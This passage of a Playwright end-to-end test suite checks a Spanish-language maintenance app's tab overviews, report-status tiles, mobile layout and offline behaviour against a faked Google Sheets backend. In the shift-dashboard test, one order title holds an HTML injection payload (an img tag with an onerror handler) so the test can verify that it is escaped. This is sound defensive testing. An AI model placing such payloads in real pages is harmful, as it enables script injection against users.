          const aviso = [...document.querySelectorAll('#panel-configuracion [data-aviso]')].map(x => _portadaNombreTab(x) + ': ' + x.dataset.aviso).join();
          document.querySelector('#panel-configuracion [data-cfgtab="plantillas"]').click(); await espera(80);
          const sigue = !!_cfgEdicion && !!document.querySelector('#cfgPlantillas input');
          refrescarPanelActual(); await espera(150);
          return [_enPortada('configuracion'), aviso, sigue, location.hash];
        });
        // El menú abre la portada de Variables.
        out.menu = await p.evaluate(() => { showPanel('inicio'); renderSidebarOperaciones(); const f = document.querySelector('#sidebarOperaciones [data-onclick="abrirVariables()"]'); f.click();
          return [f.textContent.trim(), _enPortada('variables'), document.querySelector('#sidebarOperaciones [aria-current="page"][data-onclick^="abrirVariables"]')?.textContent.trim()].join('|'); });
        // "Desde" y "Hasta" no se montan, y el filtro del informe cabe en su tarjeta.
        out.campos = [];
        for (const width of [390, 360, 320]) {
          await p.setViewportSize({ width, height: 700 });
          out.campos.push(await p.evaluate(async () => {
            abrirVariables('compresores'); await new Promise(x => setTimeout(x, 100));
            const c = id => document.getElementById(id).getBoundingClientRect(), d = c('varDesde-compresores'), h = c('varHasta-compresores'), caja = document.querySelector('#varContenido-compresores').getBoundingClientRect();
            const r = [d.right <= h.left + 1 || d.bottom <= h.top + 1, h.right <= caja.right + 1];
            abrirPlanMantenimiento('zipaquira'); pmMostrarSubTab('informetrimestral'); await pmRenderInformeTrimestral();
            const f = document.getElementById('pmTipo-trimestral'); r.push(f.getBoundingClientRect().right <= f.closest('.card-body').getBoundingClientRect().right); return r.join();
          }));
        }
        // 360 px y una letra más ancha: ningún nombre se sale.
        await p.setViewportSize({ width: 360, height: 660 });
        await p.addStyleTag({ content: '* { font-family: "DejaVu Sans", Verdana, sans-serif !important; }' });
        for (const k of Object.keys(ABRIR)) { await p.evaluate(() => showPanel('inicio')); await abrir(p, k); out.angosta[k] = await ver(p, k); }
        out.errs = errs; await ctx.close(); return out;
      })(),
      (async () => {
        const out = {};
        for (const [sede, rol] of [['zipaquira2', 'admin'], ['peru', 'operario'], ['zipaquira', 'operario']]) {
          const { ctx, p, errs } = await entrar(cel, sede, rol); const o = out[sede + ' ' + rol] = { noAbren: [], errs };
          for (const k of Object.keys(ABRIR)) {
            if (k === 'configuracion' && rol === 'operario') continue;
            await p.evaluate(() => showPanel('inicio')); await abrir(p, k); o[k] = await ver(p, k);
            if (!o[k].portada) continue;
            // Todas abren lo suyo al tocarlas.
            for (const sub of o[k].tabs.split(',')) {
              await p.evaluate(([k, sub]) => [...document.querySelectorAll(`#panel-${k} .portada-tabs > button`)].find(x => x.dataset[PORTADAS[k].marca] === sub).click(), [k, sub]); await p.waitForTimeout(50);
              if (!await p.evaluate(([k, sub]) => location.hash === '#/' + k + '/' + sub && !_enPortada(k) && !!document.querySelector(`#panel-${k} .inv-subpanel.active`).offsetParent, [k, sub])) o.noAbren.push(k + '/' + sub);
              await p.evaluate(k => irAPortada(k), k); await p.waitForTimeout(60);
            }
          }
          if (sede === 'peru') {
            // La configuración de la sede llega con Variables abierta: no se pierde ninguna.
            o.tarde = await p.evaluate(() => {
              const v = () => [...document.querySelectorAll('#panel-variables .portada-tabs > button')].filter(x => getComputedStyle(x).display !== 'none').map(x => x.dataset.vartab).join();
              abrirVariables(); const antes = v(); _formatosRehacer(); const enPortada = v() === antes && _enPortada('variables');
              variablesMostrarSubTab('compresores'); _formatosRehacer(); return [enPortada, v() === antes, _enPortada('variables')].join();
            });
          }
          await ctx.close();
        }
        return out;
      })(),
      (async () => {
        const { ctx, p, errs } = await entrar({ viewport: { width: 1366, height: 900 } }, 'zipaquira', 'admin'); const out = { errs };
        for (const [k, sub] of [['variables', 'secadores'], ['configuracion', 'listas'], ['planmantenimiento', 'horas'], ['inventario', 'lotes']]) {
          await abrir(p, k); const e = await ver(p, k);
          await p.click(`#panel-${k} [data-onclick$="'${sub}')"]`); await p.waitForTimeout(150); const d = await ver(p, k);
          out[k] = [e.portada, e.columnas >= 4, d.portada, d.tabs === e.tabs, d.barra === '', d.debajo, d.hash.endsWith('/' + sub)].join();
        }
        // Un enlace directo abre lo que dice, sin pasar por la portada.
        out.enlace = await p.evaluate(async () => { showPanel('inicio'); _irARuta('variables/drycoolers', { empujar: true }); await new Promise(x => setTimeout(x, 100)); return location.hash + ' ' + _enPortada('variables'); });
        await ctx.close(); return out;
      })(),
    ]);
    const todas = Object.keys(ABRIR), nombres = { variables: 'Variables Secadores', configuracion: 'Configuración Alertas', planmantenimiento: 'Plan Informe Anual', inventario: 'Inventario Stock' };
    check('Portadas (celular): Variables, Configuración, Plan de Mantenimiento e Inventario abren con todas sus pestañas a la vista, en tres columnas y casi sin bajar',
      todas.every(k => { const e = z1.entrada[k]; return e.portada && !e.debajo && e.hash === '#/' + k && e.columnas === 3 && e.ancho <= 0 && e.alto <= 860 && e.seSalen.length === 0 && e.pequenos === 0; })
      && z1.entrada.variables.tabs === 'compresores,secadores,emergencia,decorado,drycoolers,auxiliares,z1vac,z1vib,z1vdr,z1ter' && z1.entrada.configuracion.tabs.split(',').length === 11
      && z1.entrada.planmantenimiento.sola === 'configinformes true' && z1.entrada.inventario.sola === 'proveedores true', z1.entrada);
    check('Portadas (celular): un toque abre con su nombre y "‹ …"; ese botón y el gesto de volver regresan sin pasos de más, y otro "atrás" sale de la pantalla',
      todas.every(k => { const a = z1.abierta[k], v = z1.volvio[k]; return !a.portada && a.debajo && a.tabs === '' && a.barra === nombres[k] && a.pasos === z1.entrada[k].pasos + 1 && v.portada && v.hash === '#/' + k && z1.atras[k].portada && z1.atras[k].hash === '#/' + k && z1.antes[k] === '#/inicio'; }),
      { abierta: todas.map(k => z1.abierta[k].barra), volvio: todas.map(k => z1.volvio[k].hash), atras: todas.map(k => z1.atras[k].hash), antes: z1.antes });
    check('Portada de Inventario: el recuadro grande dice cómo está el stock con una sola lectura, se pone al día al volver y avisa si no se pudo leer',
      JSON.stringify(z1.stock) === JSON.stringify(['10 productos 2 sin stock · 3 con stock bajo', 1, '2', 1, '10 productos 4 sin stock · 1 con stock bajo', 'Resumen del inventario No se pudieron leer las existencias']), z1.stock);
    check('Portada de Configuración: volver con algo a medio editar no lo pierde (lo marca "Sin terminar"), y actualizar se queda en la pestaña',
      JSON.stringify(z1.edicion) === JSON.stringify([false, 'Plantillas de orden: Sin terminar', true, '#/configuracion/plantillas']), z1.edicion);
    check('Menú lateral: "Variables" abre su portada y queda marcada', z1.menu === 'Variables|true|Variables', z1.menu);
    check('Variables y Plan (celular): "Desde" y "Hasta" no se montan y el filtro del informe cabe en su tarjeta, hasta en 320 px', z1.campos.every(c => c === 'true,true,true'), z1.campos);
    check('Portadas: a 360 px y con una letra más ancha ningún nombre se sale de su recuadro', todas.every(k => z1.angosta[k].portada && z1.angosta[k].seSalen.length === 0 && z1.angosta[k].ancho <= 0), todas.map(k => [k, z1.angosta[k].seSalen, z1.angosta[k].ancho]));
    check('Portadas en las demás sedes y roles: solo donde hay cuatro pestañas o más (el Plan de Zipaquirá 2 sigue con sus dos), y todas abren lo suyo',
      Object.values(otras).every(o => o.noAbren.length === 0) && otras['zipaquira2 admin'].variables.portada && otras['zipaquira2 admin'].inventario.portada
      && !otras['zipaquira2 admin'].planmantenimiento.portada && otras['zipaquira2 admin'].planmantenimiento.tabs === 'registro,configinformes' && otras['zipaquira2 admin'].planmantenimiento.debajo && otras['zipaquira2 admin'].planmantenimiento.hash === '#/planmantenimiento/registro'
      && otras['zipaquira operario'].planmantenimiento.tabs === 'registro,horas,programa2026,informetrimestral,informesemestral,informeanual' && !/producto/.test(otras['zipaquira operario'].inventario.tabs),
      Object.fromEntries(Object.entries(otras).map(([k, o]) => [k, { noAbren: o.noAbren, plan: o.planmantenimiento.tabs, inv: o.inventario.tabs, vars: o.variables.tabs }])));
    check('Portada de Variables: si la configuración de la sede llega tarde no se pierde ninguna pestaña, ni en la portada ni adentro', otras['peru operario'].tarde === 'true,true,false', otras['peru operario'].tarde);
    check('Portadas (computador): se entra al mosaico y adentro siguen las pestañas; un enlace directo abre lo suyo', todas.every(k => pc[k] === 'true,true,false,true,true,true,true') && pc.enlace === '#/variables/drycoolers false', pc);
    check('Portadas: sin errores de JS', [z1.errs, pc.errs, ...Object.values(otras).map(o => o.errs)].flat().length === 0, { z1: z1.errs, pc: pc.errs, otras: Object.values(otras).map(o => o.errs) });
  }
  {
    // Reportes que dicen qué falta (v262): cada reporte técnico, en la portada,
    // con las reglas del cumplimiento del Dashboard.
    const { devices } = require('playwright');
    const entrar = async (opc, sede, hora, preparar) => {
      const fake = sheetsEnMemoria();
      const ctx = await b.newContext({ timezoneId: 'America/Bogota', serviceWorkers: 'block', ...opc });
      await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
      const red = { falla: false };
      await ctx.route('**/sheets/v4/**', r => (red.falla ? r.abort() : fake.route(r)));
      const p = await ctx.newPage();
      const errs = []; p.on('pageerror', e => errs.push(String(e).slice(0, 200)));
      p.on('dialog', d => d.dismiss());
      await p.clock.setFixedTime(new Date(hora));
      await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(400);
      const id = await p.evaluate(s => {
        document.getElementById('loginOverlay')?.remove();
        googleAccessToken = 'SESS.x'; usuarioRol = 'operario'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
        operacionActual = s; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES[s].spreadsheetId;
        document.body.classList.add('autenticado'); _aplicarRolUI(); renderSidebarOperaciones();
        _cacheFilasPorHoja = null;
        return GOOGLE_CONFIG.spreadsheetId;
      }, sede);
      preparar?.(fake, id);
      return { ctx, p, errs, fake, id, red };
    };
    const marcas = p => p.evaluate(() => Object.fromEntries([...document.querySelectorAll('#panel-cronograma .portada-tabs > button[data-estado]')].map(t => [t.dataset.crontab, t.dataset.estado + '/' + t.dataset.estadoTipo])));
    const llegaron = p => p.waitForFunction(() => document.querySelector('#panel-cronograma button[data-estado]:not([data-estado-tipo="cargando"])'), null, { timeout: 8000 });
    // [fecha, hora, equipo, estado] → la hoja, con una columna de más y en otro orden.
    const hoja = (equipo, filas) => [['Codigo', 'Tecnico', 'Hora', 'Fecha', 'Estado', ...(equipo ? [equipo] : [])], ...filas.map(([f, h, e, est], i) => ['X' + i, 'Ana Prueba', h, f, est || 'Activo', ...(equipo ? [e] : [])])];
    const MARTES = '2026-12-29', LUNES = '2026-12-28';
    const cel = { ...devices['iPhone 13'] };
    const [z1, reglas, peru, z2] = await Promise.all([
      (async () => {
        const { ctx, p, errs, fake, id, red } = await entrar(cel, 'zipaquira', MARTES + 'T10:20:00-05:00', (fake, id) => {
          const siete = ['Alta Presión #1', 'Alta Presión #2', 'Alta Presión #3', 'Baja Presión #1', 'Baja Presión #2', 'Baja Presión #3', 'Baja Presión #4'].map(e => [LUNES, '10:00 a.m.', 'Compresor de ' + e]);
          fake.crear(id, 'ReporteCompresores', hoja('Compresor', [...siete, ...siete.slice(0, 3).map(f => [MARTES, f[1], f[2]]), [MARTES, '10:00 a.m.', siete[5][2], 'Eliminada']]));
          // En uso desde antes y con un solo secador en la última semana: los demás no cuentan.
          fake.crear(id, 'ReporteSecadores', hoja('Secador', [['2026-12-10', '6:00 p.m.', 'Secador HOC #2'], [LUNES, '6:00 p.m.', 'Secador HOC #1'], [MARTES, '10:00 a.m.', 'Secador HOC #1']]));
          fake.crear(id, 'LecturasBombasVacio', hoja('Equipo', [['2026-12-10', '', 'BOMBA DE VACIO SULLAIR 3'], [LUNES, '', 'BOMBA DE VACIO SULLAIR 1'], [LUNES, '', 'BOMBA DE VACIO SULLAIR 2'], [MARTES, '', 'BOMBA DE VACIO SULLAIR 1']]));
          fake.crear(id, 'LecturasVibraciones', hoja('Equipo', [[LUNES, '', 'B1']]));
          fake.crear(id, 'LecturasVibracionesDrycoolers', hoja('Equipo', [['2026-12-22', '', 'B1']]));
          // Con miles de filas vacías debajo: se mide dónde terminan sus datos.
          fake.crear(id, 'ReporteDecorado', hoja('Compresor', [[MARTES, '10:00 a.m.', 'Compresor NX V55']]), 5000);
          // Una hoja sin sus columnas: no se sabe, y no se dice que falta.
          fake.crear(id, 'ReporteEmergencia', [['Otra'], ['x']], 5000);
        });
        await p.evaluate(() => { showPanel('inicio'); });
        const n = fake.peticiones.length;
        await p.evaluate(() => showPanel('cronograma'));
        const out = { cargando: Object.values(await marcas(p)).every(m => m === ' /cargando') };
        await llegaron(p);
        out.marcas = await marcas(p);
        const suyas = fake.peticiones.slice(n).filter(x => /batchGet/.test(x.ruta) && /ReporteEmergencia|ReporteCompresores/.test(x.ruta));
        out.lecturas = [suyas.length, suyas.every(x => !/!A\d*:ZZ/.test(x.ruta.replace(/!A1:ZZ1/g, '')))];
        out.columna = fake.peticiones.slice(n).filter(x => /batchGet/.test(x.ruta) && /\?ranges=ReporteDecorado!D2:D$/.test(decodeURIComponent(x.ruta))).length;
        out.visto = await p.evaluate(() => { const t = document.querySelector('[data-crontab="compresores"]'); return [t.querySelector('.tile-texto').innerText, t.querySelector('.tile-barra > span').style.width, _portadaNombreTab(t)].join('|'); });
        out.seSalen = await p.evaluate(() => { const f = document.createElement('style'); f.textContent = '.portada-tabs button, .portada-tabs button *, .portada-tabs button::after { font-family: "DejaVu Sans", Verdana, sans-serif !important; }'; document.head.append(f);
          const r = [...document.querySelectorAll('#panel-cronograma .portada-tabs > button')].filter(t => t.offsetParent && t.scrollWidth > t.clientWidth + 1).map(t => t.textContent.trim()); f.remove(); return r; });
        // Al guardar uno, la marca cambia al volver a la portada (sin esperar los tres minutos).
        const guardar = async (h, fila) => { fake.hoja(id, h).push(fila); await p.evaluate(h => { _invalidarCacheHoja(h); irAPortada('cronograma'); }, h); };
        await p.tap('[data-crontab="secadores"]'); await p.waitForTimeout(300);
        await guardar('LecturasBombasVacio', ['X9', 'Ana Prueba', '', MARTES, 'Activo', 'BOMBA DE VACIO SULLAIR 2']);
        out.guardado = await p.waitForFunction(() => document.querySelector('[data-crontab="z1vac"]').dataset.estado === 'Hecho hoy', null, { timeout: 5000 }).then(() => true, () => false);
        const lee = () => fake.peticiones.filter(x => /batchGet/.test(x.ruta) && /LecturasVibraciones/.test(x.ruta)).length;
        const leidas = lee();
        await p.evaluate(() => { _invalidarCacheHoja('InventarioProductos'); _cronPintarPortada(); }); await p.waitForTimeout(300);
        out.releyo = lee() - leidas;
        // A medio llenar en este celular: "Sin terminar", sin perder la cuenta.
        await p.evaluate(() => { const o = window._borradorDe; window._borradorDe = n => n === 'compresores' ? {} : o(n); _cronPintarPortada(); window._borradorDe = o; });
        out.sinTerminar = await p.evaluate(() => { const t = document.querySelector('[data-crontab="compresores"]'); return [t.dataset.aviso, t.querySelector('.tile-avance').innerText.replace(/\s*\n\s*/g, ' / '), getComputedStyle(t, '::after').content].join('|'); });
        // Sin señal: se queda con lo último, y cuando eso ya es viejo, sin marcas.
        red.falla = true;
        await p.clock.setFixedTime(new Date(MARTES + 'T10:25:00-05:00'));
        await p.evaluate(() => _cronPintarPortada()); await p.waitForTimeout(500);
        const antes = Object.keys(await marcas(p)).length;
        await p.clock.setFixedTime(new Date(MARTES + 'T10:45:00-05:00'));
        await p.evaluate(() => _cronPintarPortada()); await p.waitForTimeout(500);
        out.sinSenal = [antes > 5, Object.keys(await marcas(p)).length];
        // Vuelve la señal.
        red.falla = false;
        await p.clock.setFixedTime(new Date(MARTES + 'T10:47:00-05:00'));
        await p.evaluate(() => _cronPintarPortada()); await llegaron(p);
        out.volvio = (await marcas(p)).compresores;
        await ctx.close();
        return { ...out, errs };
      })(),
      (async () => {
        const { ctx, p, errs } = await entrar(cel, 'zipaquira', MARTES + 'T10:20:00-05:00');
        const out = await p.evaluate(() => {
          const e = (r, filas, ahora) => { const x = _estadoDeReporte(r, filas.map(([Fecha, Hora, Equipo]) => ({ Fecha, Hora: Hora || '', Equipo: Equipo || '' })), new Date(ahora)); return x.texto + '/' + x.tipo; };
          const deEquipos = (...lista) => ({ equipo: 'Compresor', horas: HORAS_REPORTE_COMPRESOR, equipos: () => lista }), franjas = deEquipos('A', 'B', 'C');
          const dia = { equipo: null, horas: null, equipos: () => [] }, semana = { equipo: 'Equipo', horas: null, juntos: true, equipos: () => ['B1', 'B2'], semanal: { desde: '2026-12-28' } };
          const a = ['2026-12-28', '10:00 p.m.', 'A'], b = ['2026-12-28', '10:00 p.m.', 'B'];
          return {
            // A las 10:30 p. m. la ventana está abierta; a la 1 de la mañana ya es la de anoche.
            noche: [e(deEquipos('A', 'B'), [a, b], '2026-12-28T22:30:00-05:00'), e(franjas, [a, b, ['2026-12-28', '6:00 p.m.', 'C']], '2026-12-29T01:00:00-05:00'), e(franjas, [], '2026-12-29T01:00:00-05:00'), e(franjas, [], '2026-12-29T02:00:00-05:00')],
            // Un equipo sin reportes hace más de una semana no cuenta como faltante; si el
            // reporte apenas empieza a usarse, cuentan todos. Sin lista, los de la semana.
            fuera: e(deEquipos('A', 'Z'), [a, ['2026-12-10', '10:00 p.m.', 'Z']], '2026-12-28T22:59:00-05:00'),
            empieza: e(franjas, [a], '2026-12-28T22:59:00-05:00'),
            sinLista: [_estadoDeReporte(deEquipos(), [], new Date('2026-12-28T22:59:00-05:00')), e(deEquipos(), [a, ['2026-12-27', '10:00 p.m.', 'X']], '2026-12-28T22:59:00-05:00')],
            dia: [e(dia, [], '2026-12-29T09:00:00-05:00'), e(dia, [['2026-12-29']], '2026-12-29T09:00:00-05:00')],
            semana: [e(semana, [], '2026-12-26T09:00:00-05:00'), e(semana, [], '2026-12-28T09:00:00-05:00'), e(semana, [], '2026-12-30T09:00:00-05:00'), e(semana, [['2026-12-29', '', 'B1']], '2027-01-03T09:00:00-05:00'), e(semana, [['2026-12-29', '', 'B1']], '2027-01-04T09:00:00-05:00')],
          };
        });
        await ctx.close();
        return { ...out, errs };
      })(),
      (async () => {
        const { ctx, p, errs } = await entrar({ viewport: { width: 1366, height: 800 } }, 'peru', MARTES + 'T10:20:00-05:00', (fake, id) => {
          fake.crear(id, 'LecturasSecadores', hoja('Equipo', [['2026-12-10', '', 'S1'], [LUNES, '', 'SCA1'], [LUNES, '', 'SCA2'], [MARTES, '', 'SCA1']]));
        });
        await p.evaluate(() => { showPanel('inicio'); showPanel('cronograma'); });
        await llegaron(p);
        const out = { marcas: await marcas(p), encima: await p.evaluate(() => [...document.querySelectorAll('#panel-cronograma .portada-tabs > button[data-estado]')].filter(t => t.offsetWidth < 160).length) };
        await ctx.close();
        return { ...out, errs };
      })(),
      (async () => {
        const { ctx, p, errs, fake } = await entrar(cel, 'zipaquira2', MARTES + 'T10:20:00-05:00', (fake, id) => fake.crear(id, 'ReporteCompresores', hoja('Compresor', [])));
        const leyo = () => fake.peticiones.some(x => /batchGet/.test(x.ruta) && /Fecha|!A1:ZZ1/.test(x.ruta));
        await p.evaluate(() => showPanel('inicio')); await p.waitForTimeout(500);
        const enInicio = leyo();
        await p.evaluate(() => showPanel('cronograma')); await p.waitForTimeout(1200);
        const out = { marcas: await marcas(p), enInicio };
        await ctx.close();
        return { ...out, errs };
      })(),
    ]);
    check('Reportes (portada): cada reporte técnico dice cómo va en la ventana de ahora, por equipos, con su barra y sin contar los eliminados', z1.marcas.compresores === 'Ahora 3 de 7/falta'
      && z1.marcas.secadores === 'Hecho 10 a.m./hecho' && z1.marcas.drycoolers === 'Ahora 0 de 4/falta' && z1.visto === 'Ahora 3 de 7|43%|Compresores', [z1.marcas, z1.visto]);
    check('Reportes (portada): los de una vez al día dicen lo de hoy y los semanales, lo de esta semana', z1.marcas.presiondrycooler === 'Falta hoy/pendiente' && z1.marcas.z1vac === 'Hoy 1 de 2/pendiente'
      && z1.marcas.z1vib === 'Hecho 28/12/hecho' && z1.marcas.z1vdr === 'Toca hoy/pendiente', z1.marcas);
    check('Reportes (portada): Máquinas de Formación cuenta sus siete máquinas de hoy, sin darse por atrasada; lo que no se pudo saber va sin marca', z1.marcas.formacion === 'Hoy 0 de 7/luego' && !('temporal' in z1.marcas) && !('emergencia' in z1.marcas), z1.marcas);
    check('Reportes (portada): una hoja con miles de filas vacías debajo también se cuenta, midiéndola una sola vez', z1.marcas.decorado === 'Ahora 1 de 2/falta' && z1.columna === 1, [z1.marcas.decorado, z1.columna]);
    check('Reportes (portada): las marcas llegan en una sola lectura de sus columnas (más la de los encabezados) y mientras tanto el mosaico ya se usa', z1.cargando && JSON.stringify(z1.lecturas) === '[2,true]', [z1.cargando, z1.lecturas]);
    check('Reportes (portada): al guardar un reporte su marca cambia enseguida; lo que no es un reporte no vuelve a leer', z1.guardado && z1.releyo === 0, [z1.guardado, z1.releyo]);
    check('Reportes (portada): uno a medio llenar dice "Sin terminar" sin perder la cuenta', z1.sinTerminar === 'Sin terminar|Sin terminar / Ahora 3 de 7|none', z1.sinTerminar);
    check('Reportes (portada): sin señal se queda con lo último, no inventa cuando ya es viejo y vuelve sola', JSON.stringify(z1.sinSenal) === '[true,0]' && z1.volvio === 'Ahora 3 de 7/falta', [z1.sinSenal, z1.volvio]);
    check('Estado de un reporte por franjas: de noche mira la del día anterior, y una ventana que ya cerró no dice "falta ahora"',
      JSON.stringify(reglas.noche) === JSON.stringify(['Hecho 10 p.m./hecho', '10 p.m. · 2 de 3/paso', '10 p.m. · 0 de 3/paso', 'Ahora 0 de 3/falta']) && reglas.fuera === 'Hecho 10 p.m./hecho'
      && reglas.empieza === 'Ahora 1 de 3/falta' && JSON.stringify(reglas.sinLista) === JSON.stringify([null, 'Ahora 1 de 2/falta']), reglas);
    check('Estado de un reporte diario y de uno semanal (el de prueba, los lunes): "Toca el lunes", "Toca hoy", "Falta del lunes" y vuelve a empezar cada semana', JSON.stringify(reglas.dia) === JSON.stringify(['Falta hoy/pendiente', 'Hecho hoy/hecho'])
      && JSON.stringify(reglas.semana) === JSON.stringify(['Toca el lunes/luego', 'Toca hoy/pendiente', 'Falta del lunes/pendiente', 'Hecho 29/12/hecho', 'Toca hoy/pendiente']), [reglas.dia, reglas.semana]);
    check('Reportes (portada) en Perú: por día y por equipo; en Zipaquirá 2, cuántos van hoy sin darlos por atrasados, y su Inicio no los lee', peru.marcas.lsec === 'Hoy 1 de 2/pendiente' && peru.marcas.compresores === 'Hoy 0 de 7/pendiente' && !('formacion' in peru.marcas)
      && peru.encima === 0 && JSON.stringify(z2.marcas) === JSON.stringify({ compresores: 'Hoy 0 de 22/luego', formacion: 'Hoy 0 de 7/luego', z2sec: 'Hoy 0 de 9/luego', z2vac: 'Hoy 0 de 14/luego' }) && !z2.enInicio, [peru, z2]);
    check('Reportes (portada, celular): la marca cabe hasta con una letra más ancha', z1.seSalen.length === 0, z1.seSalen);
    check('Reportes que dicen qué falta: sin errores de JS', [z1, reglas, peru, z2].every(x => x.errs.length === 0), [z1.errs, reglas.errs, peru.errs, z2.errs]);
  }
  {
    // Inicio, el tablero del turno (v263): la tarjeta del turno con su avance
    // y "Por hacer", de lo más urgente a lo menos, cada cosa a un toque.
    const { devices } = require('playwright');
    const DIA = '2026-12-29', AYER = '2026-12-28';
    const hoja = (equipo, filas) => [['Codigo', 'Fecha', 'Hora', 'Estado', ...(equipo ? [equipo] : [])], ...filas.map(([f, h, e], i) => ['X' + i, f, h, 'Activo', ...(equipo ? [e] : [])])];
    const entrar = async (opc, sede, rol, hora, preparar) => {
      const fake = sheetsEnMemoria(), red = { falla: false };
      const ctx = await b.newContext({ timezoneId: 'America/Bogota', serviceWorkers: 'block', ...opc });
      await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
      await ctx.route('**/sheets/v4/**', r => (red.falla ? r.abort() : fake.route(r)));
      const p = await ctx.newPage();
      const errs = []; p.on('pageerror', e => errs.push(String(e).slice(0, 200)));
      p.on('dialog', d => d.dismiss());
      await p.clock.setFixedTime(new Date(hora));
      await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(400);
      const id = await p.evaluate(([s, rol]) => {
        document.getElementById('loginOverlay')?.remove();
        googleAccessToken = 'SESS.x'; usuarioRol = rol; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
        operacionActual = s; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES[s].spreadsheetId;
        document.body.classList.add('autenticado'); _aplicarRolUI(); renderSidebarOperaciones(); _ajustarAccesosDeLaSede();
        _cacheFilasPorHoja = null;
        return GOOGLE_CONFIG.spreadsheetId;
      }, [sede, rol]);
      await preparar?.(fake, id, p);
      return { ctx, p, errs, fake, id, red };
    };
    const equiposDe = p => p.evaluate(() => Object.fromEntries(_reportesMedidos().map(r => [r.hoja, r.equipos()])));
    const tablero = p => p.evaluate(() => ({ turno: document.getElementById('accesoReporteBtn').innerText.replace(/\s+/g, ' ').trim(),
      hacer: [...document.querySelectorAll('.por-hacer')].map(x => x.innerText.replace(/\s+/g, ' ').trim()), tonos: [...document.querySelectorAll('.por-hacer')].map(x => x.dataset.tono || '').join(',') }));
    const listo = p => p.waitForFunction(() => document.querySelector('.por-hacer') && !document.querySelector('.por-hacer.cargando'), null, { timeout: 8000 });
    const cel = { ...devices['iPhone 13'], viewport: { width: 360, height: 740 } };
    const [z1, calma, otras] = await Promise.all([
      (async () => {
        const { ctx, p, errs, fake, id } = await entrar(cel, 'zipaquira', 'admin', DIA + 'T10:20:00-05:00', async (fake, id, p) => {
          const equipos = await equiposDe(p);
          fake.crear(id, 'ReporteCompresores', hoja('Compresor', [...equipos.ReporteCompresores.map(e => [AYER, '10:00 a.m.', e]), ...equipos.ReporteCompresores.slice(0, 3).map(e => [DIA, '10:00 a.m.', e])]));
          ['ReporteSecadores:Secador', 'ReporteDecorado:Compresor', 'ReporteEmergencia:Compresor'].forEach(x => { const [h, eq] = x.split(':'); fake.crear(id, h, hoja(eq, equipos[h].map(e => [DIA, '10:00 a.m.', e]))); });
          fake.crear(id, 'ReporteDrycoolers', hoja('Drycooler', [[AYER, '10:00 a.m.', equipos.ReporteDrycoolers[0]]]));
          fake.crear(id, 'ReportePresionDrycooler', hoja('', [[DIA, '']]));
          ['LecturasVibraciones', 'LecturasVibracionesDrycoolers'].forEach(x => fake.crear(id, x, hoja('Equipo', [[AYER, '', 'A']])));
          const [b1, b2, b3] = equipos.LecturasBombasVacio;
          fake.crear(id, 'LecturasBombasVacio', hoja('Equipo', [['2026-12-10', '', b3], [AYER, '', b1], [AYER, '', b2], [DIA, '', b1]]));
          const ids = await p.evaluate(() => { const c = _contextoCronogramaAhora('zipaquira'); return c.turno.checkpoints.flatMap(cp => cp.bloques.filter(x => (x.actividad[c.diaSemana] || '').trim()).map(x => x.id)); });
          // Marcada, no realizada, de otro día y una actividad agregada en el turno.
          fake.crear(id, 'CronogramaRegistros', [['Fecha', 'TurnoId', 'ActividadId', 'Realizado'], [DIA, 'T', ids[0], 'SI'], [DIA, 'T', ids[1], 'NO'], [AYER, 'T', ids[2], 'SI']]);
          const turno = await p.evaluate(() => _contextoCronogramaAhora('zipaquira').turno.id);
          fake.crear(id, 'CronogramaActividadesAdicionales', [['Fecha', 'TurnoId', 'ActividadId', 'Descripcion'], [DIA, turno, 'ad1', 'Lavar el filtro'], [AYER, turno, 'ad0', 'Otra']]);
        });
        await p.evaluate(() => {
          allOrdenes = [{ id: 'O"1\'', NumeroOrden: 'OT-14', Estado: 'Pendiente', Prioridad: 'Urgente', Title: '<img src=x onerror="window._mal=1">Fuga', Equipo: 'CA1' }, { id: 'O2', NumeroOrden: 'OT-15', Estado: 'En ejecución' }];
          _notifBadgeEstado = { visible: true, texto: '3' };
          showPanel('novedades');
        });
        const n = fake.peticiones.length;
        await p.evaluate(() => showPanel('inicio'));
        const out = { cargando: await p.evaluate(() => document.querySelector('.por-hacer.cargando')?.textContent || '') };
        await listo(p);
        out.tablero = await tablero(p);
        out.escapado = await p.evaluate(() => [window._mal || 0, document.querySelectorAll('#porHacerLista img').length]);
        // Cabe en el celular, hasta con una letra más ancha.
        out.medidas = await p.evaluate(() => { const f = document.createElement('style'); f.textContent = '#panel-inicio * { font-family: "DejaVu Sans", Verdana, sans-serif !important; }'; document.head.append(f);
          const k = [...document.querySelectorAll('#kpisInicio .kpi-card')];
          const r = [document.documentElement.scrollWidth - innerWidth, new Set(k.map(x => x.offsetTop)).size, [...document.querySelectorAll('#inicioTablero button, #kpisInicio button')].filter(x => x.offsetParent && x.scrollWidth > x.clientWidth + 1).length, [...document.querySelectorAll('button.por-hacer')].filter(x => x.offsetHeight < 44).length]; f.remove(); return r; });
        // Cada cosa lleva a lo suyo.
        const ir = async i => { await p.evaluate(() => showPanel('inicio')); await listo(p); await p.locator('.por-hacer').nth(i).tap(); await p.waitForTimeout(400); return p.evaluate(() => decodeURIComponent(location.hash) + (location.hash.startsWith('#/cronograma') ? ' ' + _enPortada('cronograma') : '')); };
        out.ventana = await ir(0);
        const leer = () => fake.peticiones.slice(n).filter(x => /batchGet/.test(x.ruta) && /ReporteCompresores/.test(x.ruta) && !/A1:ZZ1/.test(x.ruta)).length;
        await p.waitForFunction(() => document.querySelector('.portada-hero-avance') && document.querySelector('#panel-cronograma .portada-hero-avance'), null, { timeout: 8000 });
        out.enReportes = await p.evaluate(() => document.querySelector('#panel-cronograma .portada-hero-avance').textContent.trim());
        out.lecturas = leer();
        out.orden = await ir(1);
        out.unReporte = await ir(2);
        out.avisos = await ir(3).then(() => p.evaluate(() => { const v = document.getElementById('dropdownNotificaciones').style.display; toggleDropdownNotificaciones(); return v; }));
        await p.evaluate(() => showPanel('inicio')); await p.tap('#accesoReporteBtn'); await p.waitForTimeout(300);
        out.turno = await p.evaluate(() => location.hash);
